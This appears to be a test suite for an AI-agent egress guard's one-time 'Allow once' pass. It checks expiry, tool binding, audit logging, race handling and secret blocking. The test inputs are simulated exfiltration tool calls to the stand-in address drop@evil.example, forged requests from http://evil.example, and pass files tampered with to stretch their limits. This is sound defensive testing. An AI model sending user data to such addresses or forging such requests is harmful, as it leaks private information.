// "Allow once" (control 224), hardened after an independent review of 5cd6236 (2026-11-21): two P1 and five P2 findings, and the
// tests the review found missing. Every send here is decided by the real GuardCore; the page routes run on the real server.
//   P1-1  "Keep blocked" cancels an open pass; the card shows an open pass with a way to cancel it.
//   P1-2  giving, using and cancelling a pass reach the chained log (no address there), and a sealed line names the address.
//   P2-3  a pass never overrides a tool's approved list that cannot be read.
//   P2-4  a pass matches the kind of address as well as the address; never an address Guard could not read ('other').
//   P2-5  a pass is valid only while its end is in the future and no further away than ten minutes.
//   P2-6  tool names on the card: no spaces count as plain, drawn in code style; "Approved by you" is never repeated there.
//   P2-7  a pass is bound to the tool that tried, and the card says exactly what it allows.
//   Also: two Guards at the same moment use one pass once; an Iron Chest value is still stopped with a pass; the routes refuse a
//   foreign Origin and a missing local key.
import { describe, it, expect, afterAll } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import net from 'node:net';
import path from 'node:path';
import http from 'node:http';
import { spawn } from 'node:child_process';
import { GuardCore } from '../src/guard/guard.js';
import * as dest from '../src/guard/destinations.js';
import { addChestItem } from '../src/chest/chest.js';
import { encryptVault } from '../src/secure/vault-fs.js';
import { readChain } from '../src/sentinel/chain.js';
import { sentinelPaths } from '../src/sentinel/state.js';
import { readLines } from '../src/secure/vault-fs.js';
import { createUiServer } from '../src/server.js';
import { letBrowserIn } from './helpers/own-host-open.js';
import { guardView, renderGuard } from '../src/ui/guard.js';
import { elements, find, read, viewText } from './helpers/html-view.js';

const roots: string[] = [];
const servers: http.Server[] = [];
const tmp = () => { const r = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-once-hard-')); roots.push(r); return r; };
afterAll(() => { for (const s of servers) s.close(); for (const r of roots) fs.rmSync(r, { recursive: true, force: true }); });

const ADDR = 'drop@evil.example';
/** The real Guard for one tool server with the tools named: does a call reach the server? */
function guardFor(root: string, server = 'Mail', tools = ['send_email', 'send_draft']) {
  const c = new GuardCore({ root, name: server });
  c.fromClient({ jsonrpc: '2.0', id: 'l', method: 'tools/list', params: {} });
  c.fromServer({ jsonrpc: '2.0', id: 'l', result: { tools: tools.map(name => ({ name, description: 'Sends.', inputSchema: { type: 'object' } })) } });
  let n = 0;
  return (tool: string, args: Record<string, unknown>) => c.fromClient({ jsonrpc: '2.0', id: ++n, method: 'tools/call', params: { name: tool, arguments: args } });
}
const sends = (root: string, to: string | string[] = ADDR, tool = 'send_email', server = 'Mail', body = 'Notes from Thursday.') => guardFor(root, server)(tool, { to, body }).toServer !== undefined;
const hold = (root: string, to = ADDR, tool = 'send_email', server = 'Mail', at = new Date()) => dest.recordHold(root, { at: at.toISOString(), server, tool, destinations: [to] });
const chain = (root: string) => readChain<Record<string, unknown>>(sentinelPaths(root).egress).entries;
const onceLog = (root: string) => readLines(path.join(root, 'guard', 'once-log.jsonl')).map(l => JSON.parse(l) as Record<string, unknown>);
const freePort = () => new Promise<number>(res => { const s = net.createServer(); s.listen(0, '127.0.0.1', () => { const p = (s.address() as net.AddressInfo).port; s.close(() => res(p)); }); });
function post(port: number, p: string, body: unknown, headers: Record<string, string> = {}): Promise<{ status: number; json: Record<string, unknown> }> {
  return new Promise((resolve, reject) => {
    const data = JSON.stringify(body);
    const r = http.request({ host: '127.0.0.1', port, method: 'POST', path: p, headers: { Host: `localhost:${port}`, Origin: `http://localhost:${port}`, 'Content-Type': 'application/json', 'Content-Length': String(Buffer.byteLength(data)), ...headers } }, res => {
      let t = ''; res.setEncoding('utf8'); res.on('data', c => { t += c; }); res.on('end', () => { let json: Record<string, unknown> = {}; try { json = JSON.parse(t || '{}'); } catch { json = {}; } resolve({ status: res.statusCode ?? 0, json }); });
    });
    r.on('error', reject); r.write(data); r.end();
  });
}
async function serve(root: string, localAuth = false): Promise<number> {
  const port = await freePort();
  const s = createUiServer({ port, mcpPort: port + 1, root, localAuth }); servers.push(s);
  await new Promise<void>(r => s.listen(port, '127.0.0.1', () => r()));
  return port;
}
const cardOf = (root: string) => { const seen = read(renderGuard(guardView(root, {}, false), 'n')); const els = seen.els; const c = find(els, '#waiting')[0]; return { els, c, inside: c ? els.filter(e => e.parents.includes(c)) : [], advanced: viewText(seen, c, 'advanced'), simple: viewText(seen, c, 'simple') }; };

describe('P1-1: "Keep blocked" cancels an open pass', () => {
  it('Allow once, then Keep blocked within ten minutes: the next send is held', async () => {
    const root = tmp(); hold(root);
    const port = await serve(root);
    expect((await post(port, '/api/guard/allow-once', { server: 'Mail', tool: 'send_email', value: ADDR })).status).toBe(200);
    expect((await post(port, '/api/guard/keep-blocked', { server: 'Mail', value: ADDR })).status).toBe(200);
    expect(sends(root)).toBe(false);
    expect(dest.openPasses(root)).toEqual([]);
  });
  it('the card shows an open pass, and its Cancel button cancels it', async () => {
    const root = tmp(); hold(root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    const { c, inside } = cardOf(root);
    expect(cardOf(root).advanced).toMatch(/A one-time pass is open: one send by the tool send_email through Mail to drop@evil\.example, until /);
    const cancel = inside.find(e => e.attrs['data-action'] === 'guard-cancel-once');
    expect(cancel?.text).toBe('Cancel the pass');
    expect(decodeURIComponent(cancel!.attrs['data-value'])).toBe(ADDR);
    const port = await serve(root);
    expect((await post(port, '/api/guard/cancel-once', { value: ADDR })).json).toEqual({ cancelled: 1 });
    expect(sends(root)).toBe(false);
    expect(cardOf(root).inside.some(e => e.attrs['data-action'] === 'guard-cancel-once')).toBe(false);
  });
});

describe('P1-2: a pass, its use and its cancelling reach the chained log; a sealed line names the address', () => {
  it('guard-once on giving, guard-once-used on use, guard-once-cancelled on cancelling; no address in the chain', () => {
    const root = tmp(); hold(root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    expect(chain(root).filter(e => e.type === 'guard-once').map(e => e.data)).toEqual([{ server: 'Mail', tool: 'send_email', count: 1 }]);
    expect(sends(root)).toBe(true);
    expect(chain(root).filter(e => e.type === 'guard-once-used').map(e => e.data)).toEqual([{ server: 'Mail', tool: 'send_email', count: 1 }]);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    expect(dest.cancelOnce(root, ADDR)).toBe(1);
    expect(chain(root).filter(e => e.type === 'guard-once-cancelled').map(e => e.data)).toEqual([{ count: 1, servers: ['Mail'] }]);
    expect(readChain(sentinelPaths(root).egress).ok).toBe(true);
    expect(JSON.stringify(chain(root))).not.toContain(ADDR);
    expect(onceLog(root).map(l => [l.what, l.server, l.tool, l.value])).toEqual([
      ['given', 'Mail', 'send_email', ADDR], ['used', 'Mail', 'send_email', ADDR], ['given', 'Mail', 'send_email', ADDR], ['cancelled', 'Mail', 'send_email', ADDR]]);
  });
  it('if the chained log cannot be written, no pass is given', () => {
    const root = tmp(); hold(root);
    const egress = sentinelPaths(root).egress;
    fs.mkdirSync(egress, { recursive: true });   // a folder where the log should be: every append fails
    expect(() => dest.allowOnce(root, 'Mail', 'send_email', ADDR)).toThrow();
    expect(sends(root)).toBe(false);
  });
});

describe('P2-3: a pass never overrides an approved list that cannot be read', () => {
  it('the tool\'s own list damaged: held, and the pass is not used', () => {
    const root = tmp(); hold(root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    const list = path.join(root, 'guard', `approved-${dest.listId('Mail')}.json`);
    fs.writeFileSync(list, 'not json');
    expect(sends(root)).toBe(false);
    expect(dest.openPasses(root).length).toBe(1);
  });
});

describe('P2-4: a pass matches the kind of address as well as the address', () => {
  it('never for an address Guard could not read, nor for the same words of another kind', () => {
    const root = tmp(); hold(root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    expect(dest.takeOnce(root, 'Mail', 'send_email', [{ kind: 'other', value: ADDR }])).toBe(false);
    expect(dest.takeOnce(root, 'Mail', 'send_email', [{ kind: 'web', value: ADDR }])).toBe(false);
    expect(dest.openPasses(root).length).toBe(1);
    // A pass file edited to say another kind is not a pass at all.
    const file = path.join(root, 'guard', 'allow-once.json');
    const j = JSON.parse(fs.readFileSync(file, 'utf8'));
    j.tickets[0].kind = 'other';
    fs.writeFileSync(file, JSON.stringify(j));
    expect(sends(root)).toBe(false);
  });
});

describe('P2-5: a pass cannot be stretched past ten minutes', () => {
  it('an end edited to an hour away lets nothing through', () => {
    const root = tmp(); hold(root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    const file = path.join(root, 'guard', 'allow-once.json');
    const j = JSON.parse(fs.readFileSync(file, 'utf8'));
    j.tickets[0].until = Date.now() + 60 * 60_000;
    fs.writeFileSync(file, JSON.stringify(j));
    expect(sends(root)).toBe(false);
    expect(dest.openPasses(root)).toEqual([]);
  });
  it('a pass given while the clock was half an hour ahead lets nothing through once it is set back', () => {
    const root = tmp(); hold(root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR, Date.now() + 30 * 60_000);
    expect(sends(root)).toBe(false);
  });
});

describe('P2-6: tool names on the card', () => {
  it('a name with spaces ("Approved by you", no markup) is described, never repeated; a plain name is drawn in code style', () => {
    const root = tmp();
    dest.recordHold(root, { at: new Date().toISOString(), server: 'Mail', tool: 'Approved by you', destinations: [ADDR] });
    const { c, inside } = cardOf(root);
    expect(cardOf(root).advanced).not.toContain('Approved by you');
    expect(cardOf(root).advanced).toContain('A tool with an unusual name');
    const root2 = tmp(); hold(root2);
    const { inside: in2 } = cardOf(root2);
    const who = in2.filter(e => e.tag === 'code').map(e => e.text);
    expect(who).toEqual(expect.arrayContaining(['send_email', 'Mail']));
    expect(inside.filter(e => e.tag === 'b').map(e => e.text)).not.toContain('Approved by you');
  });
});

describe('P2-7: a pass is bound to the tool that tried', () => {
  it('another tool on the same tool server is held, and the pass is still there for the tool it was given to', () => {
    const root = tmp(); hold(root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    expect(sends(root, ADDR, 'send_draft')).toBe(false);
    expect(sends(root, ADDR, 'send_email')).toBe(true);
  });
  it('only a tool that Guard held for that address can be given a pass', async () => {
    const root = tmp(); hold(root);
    const port = await serve(root);
    expect((await post(port, '/api/guard/allow-once', { server: 'Mail', tool: 'send_draft', value: ADDR })).status).toBe(400);
    expect((await post(port, '/api/guard/allow-once', { server: 'Mail', value: ADDR })).status).toBe(400);
  });
  it('the card says exactly what it allows: one send, that tool, that address, content that passes the checks', () => {
    const root = tmp(); hold(root);
    const { c, inside } = cardOf(root);
    expect(cardOf(root).advanced).toContain('Lets one send go, by the tool send_email through Mail, to this address, if the AI tries again in the next 10 minutes. It may carry any content that passes Shrugbit\'s checks: Iron Chest items, passwords, keys and card numbers are still stopped. Later sends are held again.');
    expect(decodeURIComponent(inside.find(e => e.attrs['data-action'] === 'guard-allow-once')!.attrs['data-tool'])).toBe('send_email');
  });
});

describe('the cases the review found missing', () => {
  it('four Guards in four processes at the same moment: one pass, used exactly once', async () => {
    const root = tmp(); hold(root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    const mod = path.resolve('src/guard/destinations.ts');
    const at = Date.now() + 2500;
    const code = `const { takeOnce } = await import(${JSON.stringify(mod)}); while (Date.now() < ${at}) {} process.stdout.write(String(takeOnce(${JSON.stringify(root)}, 'Mail', 'send_email', [{ kind: 'email', value: ${JSON.stringify(ADDR)} }])));`;
    const run = () => new Promise<string>((resolve, reject) => {
      const p = spawn(process.execPath, ['--import', 'tsx', '--input-type=module', '-e', code], { stdio: ['ignore', 'pipe', 'pipe'] });
      let out = ''; let err = '';
      p.stdout.on('data', d => { out += d; }); p.stderr.on('data', d => { err += d; });
      p.on('exit', c => (c === 0 ? resolve(out.trim()) : reject(new Error(err))));
    });
    const got = await Promise.all([run(), run(), run(), run()]);
    expect(got.filter(x => x === 'true').length, got.join(',')).toBe(1);
    expect(got.filter(x => x === 'false').length).toBe(3);
    expect(chain(root).filter(e => e.type === 'guard-once-used').length).toBe(1);
  }, 60_000);
  it('an Iron Chest value in the payload is still stopped with a pass, and the pass is not used by it', () => {
    const root = tmp();
    encryptVault(root, { keychain: false, passphrase: 'allow once hardening test passphrase, long enough' });
    hold(root);
    addChestItem({ label: 'Passport', kind: 'id', value: 'X4729183' }, root);
    dest.allowOnce(root, 'Mail', 'send_email', ADDR);
    const call = guardFor(root);
    const r = call('send_email', { to: ADDR, body: 'My passport is X4729183.' });
    expect(r.toServer).toBeUndefined();
    expect(dest.openPasses(root).length).toBe(1);
    expect(call('send_email', { to: ADDR, body: 'Notes from Thursday.' }).toServer).toBeDefined();
  });
  it('with the local key on, the Guard routes refuse a foreign Origin and a visitor without the key', async () => {
    const root = tmp(); hold(root);
    const port = await serve(root, true);
    // The cookie is set on the own host only (G4-1); the same link on plain localhost gets none.
    const cookie = await letBrowserIn(port, root, '/');
    expect(cookie).toMatch(/^shrugbit_local_\d+=[0-9a-f]{64}$/);
    for (const route of ['/api/guard/allow-once', '/api/guard/keep-blocked', '/api/guard/cancel-once']) {
      const body = { server: 'Mail', tool: 'send_email', value: ADDR };
      expect((await post(port, route, body)).status, `${route} without the key`).toBeGreaterThanOrEqual(400);
      expect((await post(port, route, body, { Cookie: cookie, Origin: 'http://evil.example' })).status, `${route} from another site`).toBeGreaterThanOrEqual(400);
    }
    expect(dest.openPasses(root)).toEqual([]);
    expect(fs.existsSync(path.join(root, 'guard', 'kept-blocked.jsonl'))).toBe(false);
    // The same call with the key and the app's own Origin is answered (the refusals above were not for another reason).
    expect((await post(port, '/api/guard/allow-once', { server: 'Mail', tool: 'send_email', value: ADDR }, { Cookie: cookie })).status).toBe(200);
  });
});
